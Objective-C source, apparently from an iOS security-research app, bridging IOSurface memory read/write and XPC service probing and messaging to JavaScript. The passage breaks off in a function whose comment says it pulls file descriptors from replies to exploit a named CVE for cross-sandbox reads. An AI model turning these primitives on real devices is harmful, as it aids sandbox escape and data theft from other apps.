static NSString *iosurfaceGetValueNative(NSNumber *handle, NSString *key) {
    if (!gSurfRegistry) return ryPrimErr(@"iosurfaceGetValue", @"本进程还没创建过任何 surface，先 iosurfaceCreate(props)");
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return ryPrimErr(@"iosurfaceGetValue", [NSString stringWithFormat:
                        @"unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle]);
    NSString *k = key.length ? key : @"k";
    CFTypeRef v = IOSurfaceCopyValue(surf, (__bridge CFStringRef)k);
    if (!v) return [NSString stringWithFormat:@"[get] key \"%@\" 不存在（不是错误；surface 上没有这个属性）", k];
    NSString *desc;
    if (CFGetTypeID(v) == CFDataGetTypeID()) {
        desc = [NSString stringWithFormat:@"<CFData len=%lu>", (unsigned long)CFDataGetLength((CFDataRef)v)];
    } else {
        desc = [(__bridge id)v description];
    }
    CFRelease(v);
    return desc ?: @"[get] ?";
}
static NSString *iosurfaceReleaseNative(NSNumber *handle) {
    if (!gSurfRegistry) return ryPrimErr(@"iosurfaceRelease", @"本进程还没创建过任何 surface，先 iosurfaceCreate(props)");
    if (!gSurfRegistry[handle]) return ryPrimErr(@"iosurfaceRelease", [NSString stringWithFormat:
                        @"unknown handle %@；可能已 release 过（重复 release 是唯一会让句柄消失的情形）", handle]);
    [gSurfRegistry removeObjectForKey:handle]; // ARC 释放 -> CFRelease surface
    [gSurfLockTok removeObjectForKey:handle];  // V2.4.28: 连同未配对的 Lock 令牌一起清（防残留指向已释放 surface）
    return @"[release] ok";
}
static id iosurfaceLookupNative(NSNumber *cid) {
    IOSurfaceRef surf = IOSurfaceLookup((unsigned int)[cid unsignedIntValue]);
    if (!surf) return ryPrimErr(@"iosurfaceLookup", [NSString stringWithFormat:
                        @"IOSurfaceLookup(%u) 返回 NULL；cid 必须是**本机当前活着**的 surface id（IOSurfaceGetID 来的 uint32），跨进程/已释放的 id 查不到",
                        (unsigned int)[cid unsignedIntValue]]);
    if (!gSurfRegistry) gSurfRegistry = [NSMutableDictionary dictionary];
    NSNumber *h = @(gSurfNextHandle++);
    gSurfRegistry[h] = (__bridge_transfer id)surf;
    return h;
}

// ============================================================
//  V2.4.27 WS1（2026-10-23）：IOSurface 后备内存观测通道
//  背景：iosurfaceProbe 早已能 memset 后备内存（:646），但没把 base 暴露给 JS，
//        也没有 Lock 语义 / 边界检查的 read/write。本块把已有能力安全暴露。
//  设计约束（红线）：① 纯增量——不碰 Create/句柄语义，gSurfRegistry 照旧；
//    ② read/write 内部 Lock→边界检查→访问→Unlock，off+len 越界直接报错，
//       绝不 OOB（被调函数只访问已映射区间）；③ 约定与现有桥对称：
//       read 输出 hex（同 memRead :1170）、write 输入三形态（同 memWrite :1186-1212）、
//       struct/JSON 形态回传、kr 数值回传由 JS 侧 krWhy() 反查（原生调不到 krWhy）。
// ============================================================
// memWrite 三形态（hex / "b64:…" / {b64:…}）解析，iosurfaceWrite 复用。
// 返回 nil 时 *errOut 给人话原因（自解释风格，同 ryPrimErr）。
static NSData *iosFlexData(id data, NSString **errOut) {
    if ([data isKindOfClass:[NSDictionary class]]) {
        NSString *b64 = [(NSDictionary *)data objectForKey:@"b64"];
        if (![b64 isKindOfClass:[NSString class]]) {
            *errOut = @"{b64:...} 形态缺 b64 字符串字段";
            return nil;
        }
        return [[NSData alloc] initWithBase64EncodedString:b64 options:0];
    } else if ([data isKindOfClass:[NSString class]]) {
        NSString *sv = (NSString *)data;
        if ([sv hasPrefix:@"b64:"]) {
            return [[NSData alloc] initWithBase64EncodedString:[sv substringFromIndex:4] options:0];
        }
        NSString *clean = [[[sv stringByReplacingOccurrencesOfString:@" " withString:@""]
                            stringByReplacingOccurrencesOfString:@"\n" withString:@""]
                           stringByReplacingOccurrencesOfString:@"0x" withString:@""];
        if (clean.length < 2 || (clean.length % 2) != 0) {
            *errOut = @"hex data 必须是偶数长度（每字节两个 hex 字符）；真二进制用 \"b64:…\" 或 {b64:\"…\"}";
            return nil;
        }
        NSMutableData *md = [NSMutableData dataWithCapacity:clean.length / 2];
        for (NSUInteger i = 0; i + 1 < clean.length; i += 2) {
            unsigned int b = 0;
            if (![[NSScanner scannerWithString:[clean substringWithRange:NSMakeRange(i, 2)]] scanHexInt:&b]) {
                *errOut = @"hex data 含非 hex 字符";
                return nil;
            }
            unsigned char c = (unsigned char)b; [md appendBytes:&c length:1];
        }
        return md;
    }
    *errOut = @"data 必须是 hex 串 / \"b64:…\" / {b64:\"…\"}（二进制一律走 b64）";
    return nil;
}

// 取 surface 后备内存几何信息 + 基址（不 Lock；只读访问元数据）
static NSDictionary *iosurfaceBaseAddressNative(NSNumber *handle) {
    if (!gSurfRegistry) return @{@"error": @"[iosurfaceBaseAddress error] 本进程还没创建过任何 surface（注册表为空），先 iosurfaceCreate(props)"};
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return @{@"error": [NSString stringWithFormat:
                        @"[iosurfaceBaseAddress error] unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle]};
    return @{
        @"base": @((uint64_t)(uintptr_t)IOSurfaceGetBaseAddress(surf)),
        @"allocSize": @((uint64_t)IOSurfaceGetAllocSize(surf)),
        @"rowBytes": @((uint64_t)IOSurfaceGetBytesPerRow(surf)),
        @"bytesPerElement": @((uint64_t)IOSurfaceGetBytesPerElement(surf)),
        @"width": @((uint64_t)IOSurfaceGetWidth(surf)),
        @"height": @((uint64_t)IOSurfaceGetHeight(surf)),
    };
}

// Lock surface；options 省略时按 1（ReadOnly）兜底。成功回 {kr:0, seed, base, allocSize, rowBytes}；
// 失败回 {kr:N}（JS 侧 krWhy 反查）。注意：锁语义按调用方负责成对 unlock。
static NSDictionary *iosurfaceLockNative(NSNumber *handle, NSNumber *opts) {
    if (!gSurfRegistry) return @{@"error": @"[iosurfaceLock error] 本进程还没创建过任何 surface（注册表为空），先 iosurfaceCreate(props)"};
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return @{@"error": [NSString stringWithFormat:
                        @"[iosurfaceLock error] unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle]};
    uint32_t options = (uint32_t)kIOSurfaceLockReadOnly; // 省略 opts 时默认只读
    if (opts && [opts isKindOfClass:[NSNumber class]]) options = (uint32_t)[opts unsignedIntValue];
    uint32_t seed = 0;
    kern_return_t kr = IOSurfaceLock(surf, (IOSurfaceLockOptions)options, &seed);
    if (kr != KERN_SUCCESS) return @{@"kr": @((long)kr)};
    // V2.4.28: 记录 Lock 令牌（options + seed），供 iosurfaceUnlock 原样回传
    if (!gSurfLockTok) gSurfLockTok = [NSMutableDictionary dictionary];
    NSMutableArray *stk = gSurfLockTok[handle];
    if (!stk) { stk = [NSMutableArray array]; gSurfLockTok[handle] = stk; }
    [stk addObject:@[@((unsigned)options), @((unsigned)seed)]];
    return @{
        @"kr": @0, @"seed": @(seed),
        @"base": @((uint64_t)(uintptr_t)IOSurfaceGetBaseAddress(surf)),
        @"allocSize": @((uint64_t)IOSurfaceGetAllocSize(surf)),
        @"rowBytes": @((uint64_t)IOSurfaceGetBytesPerRow(surf)),
    };
}

// Unlock：seed 语义对齐 IOSurfaceLock。
//   IOSurfaceLock(ref, opts, &seed) 产出 seed；iOS 侧 IOSurfaceUnlock(ref, opts, seed*) 的
//   第三参是「回传同一个 seed」的 in 参（SDK 原型见 main.m 顶部注释）。
//   V2.4.28 修正：① **不再丢弃返回值**——unlock 失败必须可见（否则递归锁计数泄漏、后续 Lock 莫名失败）；
//   ② 若之前用 iosurfaceLock 拿过锁，令牌表 gSurfLockTok 记着 (options, seed)，
//      这里自动按同一 options+seed 解锁（不传 seed 也能正确配对）。
//   显式传 seed 参数则优先用显式值。
static NSDictionary *iosurfaceUnlockNative(NSNumber *handle, NSNumber *seedN) {
    if (!gSurfRegistry) return @{@"error": @"[iosurfaceUnlock error] 本进程还没创建过任何 surface（注册表为空），先 iosurfaceCreate(props)"};
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return @{@"error": [NSString stringWithFormat:
                        @"[iosurfaceUnlock error] unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle]};
    uint32_t seed = 0;
    uint32_t *seedPtr = NULL;
    IOSurfaceLockOptions options = (IOSurfaceLockOptions)0;
    NSMutableArray *stk = gSurfLockTok[handle];       // 栈：每次 Lock 压入 @[options, seed]
    NSArray *top = stk.lastObject;                     // 栈顶 = 最近一次未配对的 Lock
    if (top.count >= 2) {
        options = (IOSurfaceLockOptions)[top[0] unsignedIntValue];
        seed = (uint32_t)[top[1] unsignedIntValue];
        seedPtr = &seed;
        [stk removeLastObject];                        // 出栈：一次 Lock 对一次 Unlock
        if (stk.count == 0) [gSurfLockTok removeObjectForKey:handle];
    }
    if (seedN && [seedN isKindOfClass:[NSNumber class]]) {   // 显式 seed 优先
        seed = (uint32_t)[seedN unsignedIntValue];
        seedPtr = &seed;
    }
    kern_return_t kr = IOSurfaceUnlock(surf, options, seedPtr);
    return @{@"kr": @((long)kr)};
}

// 读后备内存：内部 ReadOnly Lock → 边界检查 → hex 输出 → Unlock。
// 成功返回纯 hex 串（同 memRead）；错误返回 "[iosurfaceRead error] …"（ERRATA §2 判据）。
static NSString *iosurfaceReadNative(NSNumber *handle, NSNumber *offN, NSNumber *lenN) {
    if (!gSurfRegistry) return @"[iosurfaceRead error] 本进程还没创建过 any surface（注册表为空），先 iosurfaceCreate(props)";
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return [NSString stringWithFormat:
                        @"[iosurfaceRead error] unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle];
    uint64_t off = [offN unsignedLongLongValue];
    uint64_t len = [lenN unsignedLongLongValue];
    if (len == 0 || len > 65536) return @"[iosurfaceRead error] len must be 1..65536";
    uint64_t alloc = (uint64_t)IOSurfaceGetAllocSize(surf);
    if (off > alloc || len > alloc - off)
        return [NSString stringWithFormat:
                @"[iosurfaceRead error] oob: off=%llu + len=%llu 超出 allocSize=%llu", off, len, alloc];
    uint32_t seed = 0;
    kern_return_t kr = IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &seed);
    if (kr != KERN_SUCCESS) return [NSString stringWithFormat:
                        @"[iosurfaceRead error] IOSurfaceLock kr=%d", (int)kr];
    const unsigned char *base = (const unsigned char *)IOSurfaceGetBaseAddress(surf);
    if (!base) {   // V2.4.28: base 空指针检查——否则下面 base[off+i] 直接崩（红线：只访问已映射区间）
        IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &seed);
        return @"[iosurfaceRead error] IOSurfaceGetBaseAddress 返回 NULL（surface 未后备/几何非法）；未做任何读取";
    }
    NSMutableString *hex = [NSMutableString stringWithCapacity:len * 2];
    for (uint64_t i = 0; i < len; i++) [hex appendFormat:@"%02x", base[off + i]];
    kern_return_t ukr = IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &seed);
    if (ukr != KERN_SUCCESS)   // V2.4.28: unlock 失败必须可见（原来直接丢弃 → 锁计数泄漏不可观测）
        return [NSString stringWithFormat:
                @"[iosurfaceRead error] IOSurfaceUnlock kr=%d（读已完成 %llu 字节，但锁可能未释放）",
                (int)ukr, (unsigned long long)len];
    return hex;
}

// 写后备内存：三形态输入（hex / "b64:…" / {b64:…}，同 memWrite）→ 边界检查 →
// 默认选项 Lock → memcpy → Unlock。成功返回 {"ok":true,"written":N}；错误自解释串。
static NSString *iosurfaceWriteNative(NSNumber *handle, NSNumber *offN, id data) {
    if (!gSurfRegistry) return @"[iosurfaceWrite error] 本进程还没创建过任何 surface（注册表为空），先 iosurfaceCreate(props)";
    IOSurfaceRef surf = (__bridge IOSurfaceRef)(gSurfRegistry[handle]);
    if (!surf) return [NSString stringWithFormat:
                        @"[iosurfaceWrite error] unknown handle %@（句柄来自 iosurfaceCreate()/iosurfaceLookup()）", handle];
    NSString *err = nil;
    NSData *bytes = iosFlexData(data, &err);
    if (!bytes) return [NSString stringWithFormat:@"[iosurfaceWrite error] %@", err];
    if (bytes.length == 0) return @"[iosurfaceWrite error] data 不能为空";
    if (bytes.length > 65536) return @"[iosurfaceWrite error] len must be 1..65536";
    uint64_t off = [offN unsignedLongLongValue];
    uint64_t alloc = (uint64_t)IOSurfaceGetAllocSize(surf);
    if (off > alloc || (uint64_t)bytes.length > alloc - off)
        return [NSString stringWithFormat:
                @"[iosurfaceWrite error] oob: off=%llu + len=%lu 超出 allocSize=%llu",
                off, (unsigned long)bytes.length, alloc];
    uint32_t seed = 0;
    kern_return_t kr = IOSurfaceLock(surf, (IOSurfaceLockOptions)0, &seed);
    if (kr != KERN_SUCCESS) return [NSString stringWithFormat:
                        @"[iosurfaceWrite error] IOSurfaceLock kr=%d", (int)kr];
    unsigned char *base = (unsigned char *)IOSurfaceGetBaseAddress(surf);
    if (!base) {   // V2.4.28: base 空指针检查——否则 memcpy(base+off,…) 直接崩（红线：只访问已映射区间）
        IOSurfaceUnlock(surf, (IOSurfaceLockOptions)0, &seed);
        return @"[iosurfaceWrite error] IOSurfaceGetBaseAddress 返回 NULL（surface 未后备/几何非法）；未写入任何字节";
    }
    memcpy(base + off, bytes.bytes, bytes.length);
    kern_return_t ukr = IOSurfaceUnlock(surf, (IOSurfaceLockOptions)0, &seed);
    if (ukr != KERN_SUCCESS)   // V2.4.28: unlock 失败必须可见（原来直接丢弃 → 锁计数泄漏不可观测）
        return [NSString stringWithFormat:
                @"[iosurfaceWrite error] IOSurfaceUnlock kr=%d（已写入 %lu 字节，但锁可能未释放）",
                (int)ukr, (unsigned long)bytes.length];
    return [NSString stringWithFormat:@"{\"ok\":true,\"written\":%lu}", (unsigned long)bytes.length];
}

#pragma mark - FS
static NSString *mkdirStr(NSString *name) {
    if(name.length==0) return @"[mkdir] empty";
    NSString *dp=[docsDir() stringByAppendingPathComponent:name];
    NSError *e;
    if([[NSFileManager defaultManager] createDirectoryAtPath:dp withIntermediateDirectories:NO attributes:nil error:&e])
        return @"ok";
    return [NSString stringWithFormat:@"[mkdir error] %@", e.localizedDescription];
}

#pragma mark - 桥库开关（UI 控件 + 持久化）
static NSString *bridgeFlagPath(void) {
    NSArray *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES);
    return [docs.firstObject stringByAppendingPathComponent:@".ryc_bridges_disabled"];
}
static BOOL bridgesEnabled(void) {
    return ![[NSFileManager defaultManager] fileExistsAtPath:bridgeFlagPath()];
}
static void setBridgesEnabled(BOOL on) {
    NSString *p=bridgeFlagPath();
    if(on) [[NSFileManager defaultManager] removeItemAtPath:p error:nil];
    else [@"" writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
}

#pragma mark - 桥库加载（动态层）
static void loadBridgeFiles(JSContext *ctx) {
    if(!bridgesEnabled()) return;   // 桥库总开关关闭时不加载
    // V2.6.0：桥全部从资源包加载（内置包 + 用户 .rct），每个包/每个桥可独立禁用
    RYResourcePackManager *rpm = [RYResourcePackManager shared];
    [rpm ensureBuiltinPacks];
    for (NSString *src in [rpm enabledBridgeSources]) {
        [ctx evaluateScript:src];
    }
}

// ---- 模块1 逻辑：门控判定 ----
static NSString *probeService(const char *name) {
    if (lookUp(name) == MACH_PORT_NULL) return @"NOT_REACHABLE";
    __block NSMutableString *out = [NSMutableString stringWithString:@"REACHABLE_XPC:"];
    __block BOOL gotDispatched = NO, gotEvent = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    xpc_connection_t conn = xpc_connection_create(name, NULL);
    xpc_connection_set_event_handler(conn, ^(xpc_object_t ev) {
        @autoreleasepool {
            if (xpc_get_type(ev)==XPC_TYPE_ERROR) {
                if (!gotEvent){ const char *d=xpc_dictionary_get_string(ev,XPC_ERROR_KEY_DESCRIPTION);
                    [out appendFormat:@" CONN_INVALID(desc=%@)", d?[NSString stringWithUTF8String:d]:@"(no desc)"]; gotEvent=YES; }
            } else {
                gotDispatched=YES; gotEvent=YES; NSString *cls;
                if (xpc_get_type(ev)==XPC_TYPE_DICTIONARY){ __block NSMutableArray *ks=[NSMutableArray array];
                    xpc_dictionary_apply(ev,^bool(const char*k,xpc_object_t v){if(ks.count<10)[ks addObject:[NSString stringWithUTF8String:k]];return true;});
                    cls=[NSString stringWithFormat:@"REPLY_DICT{%@}",[ks componentsJoinedByString:@","]];
                } else cls=[NSString stringWithFormat:@"REPLY_%s", xpc_type_get_name(xpc_get_type(ev))];
                [out appendFormat:@" DISPATCHED(%@)", cls];
            }
            dispatch_semaphore_signal(sem);
        }
    });
    xpc_connection_resume(conn);
    xpc_object_t m0=xpc_dictionary_create(NULL,NULL,0); xpc_connection_send_message(conn,m0);
    xpc_object_t m1=xpc_dictionary_create(NULL,NULL,0); xpc_dictionary_set_string(m1,"command","ping"); xpc_connection_send_message(conn,m1);
    dispatch_time_t t=dispatch_time(DISPATCH_TIME_NOW,(int64_t)(2.5*NSEC_PER_SEC));
    long r=dispatch_semaphore_wait(sem,t); xpc_connection_cancel(conn);
    if (r!=0 && !gotEvent) [out appendString:@" TIMEOUT_NO_REPLY"];
    if (gotDispatched) out=[NSMutableString stringWithFormat:@"[GREEN] %@",out];
    return [out copy];
}

// ---- 模块2 逻辑：发送一条消息并收集回包 ----
static NSString *xpcSendRaw(const char *svc, xpc_object_t msg, double timeoutSec) {
    if (lookUp(svc)==MACH_PORT_NULL) return @"NOT_REACHABLE";
    __block NSMutableArray *events=[NSMutableArray array];
    dispatch_semaphore_t sem=dispatch_semaphore_create(0);
    xpc_connection_t conn=xpc_connection_create(svc,NULL);
    xpc_connection_set_event_handler(conn,^(xpc_object_t ev){
        @autoreleasepool {
            if (xpc_get_type(ev)==XPC_TYPE_ERROR){ const char*d=xpc_dictionary_get_string(ev,XPC_ERROR_KEY_DESCRIPTION);
                [events addObject:[NSString stringWithFormat:@"ERR:%@", d?[NSString stringWithUTF8String:d]:@"(no desc)"]];
            } else { NSString *cls;
                if (xpc_get_type(ev)==XPC_TYPE_DICTIONARY){ __block NSMutableArray*ks=[NSMutableArray array];
                    xpc_dictionary_apply(ev,^bool(const char*k,xpc_object_t v){if(ks.count<12)[ks addObject:[NSString stringWithUTF8String:k]];return true;});
                    cls=[NSString stringWithFormat:@"REPLY_DICT{%@}",[ks componentsJoinedByString:@","]];
                } else cls=[NSString stringWithFormat:@"REPLY_%s", xpc_type_get_name(xpc_get_type(ev))];
                [events addObject:cls];
            }
            dispatch_semaphore_signal(sem);
        }
    });
    xpc_connection_resume(conn); xpc_connection_send_message(conn,msg);
    CFAbsoluteTime deadline=CFAbsoluteTimeGetCurrent()+timeoutSec;
    while (CFAbsoluteTimeGetCurrent()<deadline){
        dispatch_time_t t=dispatch_time(DISPATCH_TIME_NOW,(int64_t)(0.25*NSEC_PER_SEC));
        if (dispatch_semaphore_wait(sem,t)==0){} else break;
    }
    xpc_connection_cancel(conn);
    if (events.count==0) return @"TIMEOUT_NO_REPLY";
    __block BOOL anyReply=NO; [events enumerateObjectsUsingBlock:^(NSString*e,NSUInteger i,BOOL*s){if([e hasPrefix:@"REPLY"])anyReply=YES;}];
    NSString *sum=[events componentsJoinedByString:@" | "];
    return anyReply?[NSString stringWithFormat:@"[GREEN] %@",sum]:sum;
}

// ---- V2.4.32 前置声明：objcHex* 的定义在文件后段（1375/1378 行），xpcFromObj 要用 ----
static NSString *objcHexFromPtr(uintptr_t p);
static uintptr_t objcHexToPtr(id v);

// ★ V2.4.32 raw 注入护栏（关键）：桥侧托管的 xpc 对象指针白名单。
//   {"__raw":"0x…"} 只能引用**经桥侧原语产出并登记**的指针。否则 JS 能塞任意野指针，
//   xpc_dictionary_set_value 会对野指针 retain → 内存破坏/崩溃（DoS 自己）。
//   上限 256，超出拒绝登记（防泄漏）。注意这不是能力面扩张：callPtr 本就能造 xpc 对象。
// ★ 值必须是**强引用**（xpc_object_t 在 ARC 下是 ObjC 强指针）：否则函数一返回，
//   ARC 就把对象释放掉，托管指针变悬垂 → 注入时 xpc retain 已释放对象 → 崩溃。
static NSMutableDictionary<NSNumber *, id> *g_xpcRawReg = nil;
static pthread_mutex_t g_xpcRawLock = PTHREAD_MUTEX_INITIALIZER;
#define RYC_RAW_MAX 256

static BOOL xpcRawRegister(uintptr_t p, id keepAlive) {
    if (!p || !keepAlive) return NO;
    pthread_mutex_lock(&g_xpcRawLock);
    if (!g_xpcRawReg) g_xpcRawReg = [NSMutableDictionary dictionary];
    if (g_xpcRawReg.count >= RYC_RAW_MAX) { pthread_mutex_unlock(&g_xpcRawLock); return NO; }
    g_xpcRawReg[@((unsigned long long)p)] = keepAlive; // 字典强引用 → 对象保活
    pthread_mutex_unlock(&g_xpcRawLock);
    return YES;
}

static BOOL xpcRawIsRegistered(uintptr_t p) {
    if (!p) return NO;
    pthread_mutex_lock(&g_xpcRawLock);
    BOOL ok = g_xpcRawReg ? (g_xpcRawReg[@((unsigned long long)p)] != nil) : NO;
    pthread_mutex_unlock(&g_xpcRawLock);
    return ok;
}

static BOOL xpcRawUnregister(uintptr_t p) {
    if (!p) return NO;
    pthread_mutex_lock(&g_xpcRawLock);
    BOOL had = NO;
    if (g_xpcRawReg && g_xpcRawReg[@((unsigned long long)p)] != nil) {
        [g_xpcRawReg removeObjectForKey:@((unsigned long long)p)]; // 释放强引用
        had = YES;
    }
    pthread_mutex_unlock(&g_xpcRawLock);
    return had;
}

// ---- JSON/OC -> xpc 对象（支持一层嵌套 dict / array / 字符串 / 数字 / 布尔）----
static xpc_object_t xpcFromObj(id obj) {
    if ([obj isKindOfClass:[NSString class]]) return xpc_string_create([obj UTF8String]);
    if ([obj isKindOfClass:[NSNumber class]]) {
        if (strcmp([obj objCType],"c")==0 || strcmp([obj objCType],"B")==0) return xpc_bool_create([obj boolValue]);
        return xpc_int64_create([obj longLongValue]);
    }
    if ([obj isKindOfClass:[NSDictionary class]]) {
        // ★ V2.4.32 raw xpc 对象注入：{"__raw":"0x…"} 直接当 xpc_object_t 使用。
        //   Fig 握手消息里带 XPC endpoint / CFURL，扁平 dict 装不下，必须能塞真对象。
        //   仅接受桥侧托管指针（护栏见 g_xpcRawReg）；未登记的一律拒绝，并回一个
        //   可辨识的字符串值，让探针一眼看出「注入被拒」，而不是把野指针塞进 xpc。
        id rawV = obj[@"__raw"];
        if ([rawV isKindOfClass:[NSString class]]) {
            uintptr_t rp = objcHexToPtr(rawV);
            if (rp) {
                if (!xpcRawIsRegistered(rp)) return xpc_string_create("__raw-not-managed");
                // ★ ARC 下 void*→xpc_object_t 必须走 __bridge（xpc_object_t 已是 ObjC 指针类型）
                return (__bridge xpc_object_t)(void *)rp;
            }
        }
        xpc_object_t d=xpc_dictionary_create(NULL,NULL,0);
        for (NSString *k in obj) xpc_dictionary_set_value(d,[k UTF8String],xpcFromObj(obj[k]));
        return d;
    }
    if ([obj isKindOfClass:[NSArray class]]) {
        xpc_object_t a=xpc_array_create(NULL,0);
        for (id e in obj) xpc_array_append_value(a,xpcFromObj(e));
        return a;
    }
    return xpc_string_create("");
}

// ============================================================
//  V2 扩展原语（2026-09-13 重构）: XPC 结构化桥 / dyld 符号 / 沙盒 / 钥匙串 / 进程
//  设计原则: 错误码/原始返回值原样回传，JS 探针侧自行解读（诚实测量，不替用户下结论）
// ============================================================

// ---- XPC 持久连接注册表（handle -> xpc_connection_t）----
// ★ V2.4.9 线程安全修复（P102–P104 SIGSEGV 定性）：注册表字典非线程安全 + close 与
//   send 并发时的连接生命周期竞争。修复：
//   ① g_xpcLock 串行化注册表操作（创建/关闭/取回）；
//   ② send 用强引用（id v）把连接对象保活到发送结束 —— 并发 close 只会 cancel 连接
//      （send_with_reply 收到 error 事件，xpcToObj 已处理），不会再 use-after-free。
//   语义：send 不加全局锁 → 跨连接/同连接并发仍可测（libxpc 自身 MT-safe）。
static NSMutableDictionary<NSNumber *, NSValue *> *g_xpcConns = nil;
static long g_xpcNextHandle = 1000;
static pthread_mutex_t g_xpcLock = PTHREAD_MUTEX_INITIALIZER;

// xpc_object_t -> ObjC（递归解析 reply；深度限 6、每层条目限 64 防 reply 轰炸）
// UINT64 转十六进制字符串回传，避免 JS Number 53 位精度丢失
static id xpcToObj(xpc_object_t o, int depth) {
    if (depth > 6) return @"[depth-limit]";
    xpc_type_t t = xpc_get_type(o);
    if (t == XPC_TYPE_DICTIONARY) {
        NSMutableDictionary *d = [NSMutableDictionary dictionary];
        __block int n = 0;
        xpc_dictionary_apply(o, ^bool(const char *k, xpc_object_t v) {
            if (n++ < 64) d[[NSString stringWithUTF8String:k]] = xpcToObj(v, depth + 1);
            return true;
        });
        return d;
    }
    if (t == XPC_TYPE_ARRAY) {
        NSMutableArray *a = [NSMutableArray array];
        __block int n = 0;
        xpc_array_apply(o, ^bool(size_t i, xpc_object_t v) {
            if (n++ < 64) [a addObject:xpcToObj(v, depth + 1)];
            return true;
        });
        return a;
    }
    if (t == XPC_TYPE_STRING) { const char *s = xpc_string_get_string_ptr(o); return s ? [NSString stringWithUTF8String:s] : @""; }
    if (t == XPC_TYPE_INT64) return @(xpc_int64_get_value(o));
    if (t == XPC_TYPE_UINT64) return [NSString stringWithFormat:@"0x%016llx", xpc_uint64_get_value(o)];
    if (t == XPC_TYPE_BOOL) return @(xpc_bool_get_value(o));
    if (t == XPC_TYPE_DOUBLE) return @(xpc_double_get_value(o));
    if (t == XPC_TYPE_DATE) return @(xpc_date_get_value(o)); // ns since epoch
    if (t == XPC_TYPE_DATA) {
        size_t l = xpc_data_get_length(o);
        const void *p = xpc_data_get_bytes_ptr(o);
        NSData *d = p ? [NSData dataWithBytes:p length:l] : [NSData data];
        return [d base64EncodedStringWithOptions:0];
    }
    return [NSString stringWithFormat:@"<%s>", xpc_type_get_name(t)]; // NULL/ERROR/FD 等只给类型名
}

static NSDictionary *xpcConnNative(NSString *svc) {
    if (![svc isKindOfClass:[NSString class]] || !svc.length) return @{@"err": @"svc-required"};
    xpc_connection_t c = xpc_connection_create([svc UTF8String], NULL);
    if (!c) return @{@"err": @"create-failed"};
    // 事件 handler 必须设（空实现即可）：默认 handler 收到 error 事件会直接 crash 进程
    xpc_connection_set_event_handler(c, ^(xpc_object_t ev) {});
    xpc_connection_resume(c);
    pthread_mutex_lock(&g_xpcLock);
    if (!g_xpcConns) g_xpcConns = [NSMutableDictionary new];
    long h = g_xpcNextHandle++;
    g_xpcConns[@(h)] = c; // xpc 对象即 ObjC 对象(NSObject<OS_xpc_object>*), ARC 直接持有
    pthread_mutex_unlock(&g_xpcLock);
    return @{@"h": @(h)};
}

static id xpcConnGet(long h) {
    // ★ 只在 g_xpcLock 内做字典读取；返回强引用 id（ARC 保活到调用方作用域结束），
    //   并发 close 只会 cancel 连接，不会让正在发送的线程拿到悬垂指针。
    pthread_mutex_lock(&g_xpcLock);
    id v = g_xpcConns[@(h)];
    pthread_mutex_unlock(&g_xpcLock);
    return v; // 同一 ObjC 类型, 直接桥回
}

static NSString *xpcCloseNative(long h) {
    pthread_mutex_lock(&g_xpcLock);
    id v = g_xpcConns[@(h)];
    if (!v) { pthread_mutex_unlock(&g_xpcLock); return @"NOT_FOUND"; }
    xpc_connection_t c = (xpc_connection_t)v;   // v 强持有：cancel 期间对象不会被释放
    xpc_connection_cancel(c);
    [g_xpcConns removeObjectForKey:@(h)];
    pthread_mutex_unlock(&g_xpcLock);
    return @"ok";
}

// 结构化收发: h=连接句柄, msg=任意嵌套 JS 对象(转 xpc_dictionary), timeoutSec<=0 为发射不等待
// 回传解析后的 reply 对象；超时 {err:timeout}；对端回 ERROR 事件时回传 "<error-type>" 字符串
static id xpcSendMsgNative(long h, NSDictionary *msg, double timeoutSec) {
    if (![msg isKindOfClass:[NSDictionary class]]) return @{@"err": @"msg-not-dict"};
    // ★ 强引用取出连接（V2.4.9）：并发 close 只 cancel 不释放，发送过程无悬垂指针
    id v = xpcConnGet(h);
    if (!v) return @{@"err": @"bad-handle"};
    xpc_connection_t c = (xpc_connection_t)v;
    xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
    for (NSString *k in msg) xpc_dictionary_set_value(m, [k UTF8String], xpcFromObj(msg[k]));
    if (timeoutSec <= 0) {
        xpc_connection_send_message(c, m);
        return @"SENT";
    }
    __block id reply = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    xpc_connection_send_message_with_reply(c, m, dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^(xpc_object_t r) {
        reply = xpcToObj(r, 0);
        dispatch_semaphore_signal(sem);
    });
    // ARC: 新 SDK 中 xpc 对象已桥接为 ObjC 对象, 禁止 xpc_release(等价 [release])，生命周期由 ARC 管理
    dispatch_time_t t = dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeoutSec * NSEC_PER_SEC));
    if (dispatch_semaphore_wait(sem, t) != 0) return @{@"err": @"timeout"};
    return reply;
}

// 结构化收发并抽取回包中的真实 fd（解锁 CVE-2026-112706 跨沙盒读）：
// reply 是含 FD 类型的 xpc dict，xpcToObj 会把 FD 序列化为 "<fd>" 占位字符串而丢弃真实 fd。
// 故在回包回调内、xpcToObj 序列化之前，对 fdKeys 逐个调用 xpc_dictionary_dup_fd 取真实 fd（int）。
// 只给读：dup_fd 复制内核已打开的 fd，不改任何状态，符合红线（不写/System、不碰守护态）。
// fdKeys=nil 时退化为普通 xpcSendMsg（返回 {reply, fds:{}}），调用方无需分支。
static NSDictionary *xpcSendMsgFdNative(long h, NSDictionary *msg, double timeoutSec, NSArray *fdKeys) {
